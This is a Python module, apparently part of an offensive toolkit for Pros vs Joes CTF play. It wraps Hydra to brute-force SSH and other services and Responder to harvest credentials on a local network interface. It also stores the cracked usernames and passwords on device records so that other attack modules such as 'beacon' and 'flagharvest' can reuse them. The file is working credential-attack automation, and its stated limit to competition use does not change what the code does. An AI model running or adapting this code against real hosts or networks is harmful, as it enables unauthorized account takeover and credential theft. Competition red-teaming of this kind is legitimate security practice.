"""
credattack - credential attack tooling wrapper for CTF-authorized use.

Wraps Hydra (brute-force) and Responder (credential harvesting). Both are
external binaries discovered via shutil.which() — the cartridge degrades
cleanly when they're not installed.

Cracked credentials are parsed from Hydra output and stored on the target
Device entity so other cartridges (beacon, flagharvest) can reuse them.

PvJ-authorized offensive capability — for use against opponent infrastructure
only.
"""
from __future__ import annotations

import re
import shutil
import subprocess

from ..cartridge import Cartridge, CartridgeError

_HYDRA_RE = re.compile(
    r"\[(\d+)\]\[(\w+)\]\s+host:\s+(\S+)\s+login:\s+(\S+)\s+password:\s+(\S*)"
)


def parse_hydra(output: str) -> list[dict]:
    """Extract cracked credentials from Hydra stdout. Pure/testable."""
    creds = []
    for m in _HYDRA_RE.finditer(output):
        creds.append({"port": int(m.group(1)), "service": m.group(2),
                      "host": m.group(3), "login": m.group(4),
                      "password": m.group(5)})
    return creds


class CredAttack(Cartridge):
    NAME = "credattack"
    DESCRIPTION = "credential attacks — Hydra brute-force + Responder harvesting"

    def _store_creds(self, host: str, parsed: list[dict]) -> int:
        """Store parsed Hydra results on the target Device."""
        dev = self.ctx.operation.find_device(host) if self.ctx.operation else None
        if not dev or not parsed:
            return 0
        stored = 0
        for c in parsed:
            dev.add_credential(username=c["login"], password=c["password"],
                               source="hydra")
            stored += 1
        self.ctx.log.info(f"credattack: stored {stored} credential(s) on {host}")
        return stored

    def _hydra(self, host: str, **kwargs) -> dict:
        """Run Hydra brute-force against a target service."""
        hydra = shutil.which("hydra")
        if not hydra:
            return {"host": host, "mode": "hydra", "available": False,
                    "error": "hydra not installed"}

        service = kwargs.get("service", "ssh")
        user_list = kwargs.get("user_list", "")
        pass_list = kwargs.get("pass_list", "")
        user = kwargs.get("user", "root")

        cmd = [hydra]
        if user_list:
            cmd.extend(["-L", user_list])
        else:
            cmd.extend(["-l", user])
        if pass_list:
            cmd.extend(["-P", pass_list])
        else:
            return {"host": host, "mode": "hydra", "available": True,
                    "error": "pass_list required"}

        cmd.extend([host, service])

        self.ctx.log.info(f"credattack: hydra {service} against {host}")
        try:
            cp = subprocess.run(
                cmd, capture_output=True, text=True, timeout=600,
            )
            output = cp.stdout[-2000:] if cp.stdout else ""
            parsed = parse_hydra(output)
            stored = self._store_creds(host, parsed)
            return {"host": host, "mode": "hydra", "available": True,
                    "returncode": cp.returncode,
                    "output": output,
                    "cracked": parsed, "stored": stored,
                    "errors": cp.stderr[-500:] if cp.stderr else ""}
        except subprocess.TimeoutExpired:
            return {"host": host, "mode": "hydra", "available": True,
                    "error": "timed out"}

    def _responder(self, **kwargs) -> dict:
        """Run Responder for credential harvesting on the local network."""
        responder = shutil.which("responder") or shutil.which("Responder.py")
        if not responder:
            return {"mode": "responder", "available": False,
                    "error": "responder not installed"}

        interface = kwargs.get("interface", "eth0")
        timeout_secs = kwargs.get("timeout", 120)

        cmd = [responder, "-I", interface, "-w"]
        self.ctx.log.info(f"credattack: responder on {interface} for {timeout_secs}s")
        try:
            cp = subprocess.run(
                cmd, capture_output=True, text=True, timeout=timeout_secs,
            )
            return {"mode": "responder", "available": True,
                    "returncode": cp.returncode,
                    "output": cp.stdout[-2000:] if cp.stdout else ""}
        except subprocess.TimeoutExpired:
            return {"mode": "responder", "available": True,
                    "output": "completed (timeout is normal for responder)"}

    def run(self, target=None, **kwargs) -> dict:
        mode = kwargs.get("mode", "hydra")

        if mode == "hydra":
            host = target or kwargs.get("host")
            if not host:
                raise CartridgeError("credattack hydra needs target=<ip>")
            return self._hydra(host, **kwargs)
        elif mode == "responder":
            return self._responder(**kwargs)
        else:
            raise CartridgeError(f"unknown credattack mode: {mode}")

    def check_tools(self) -> dict:
        """Report which attack tools are available on this system."""
        return {
            "hydra": bool(shutil.which("hydra")),
            "responder": bool(shutil.which("responder") or shutil.which("Responder.py")),
        }
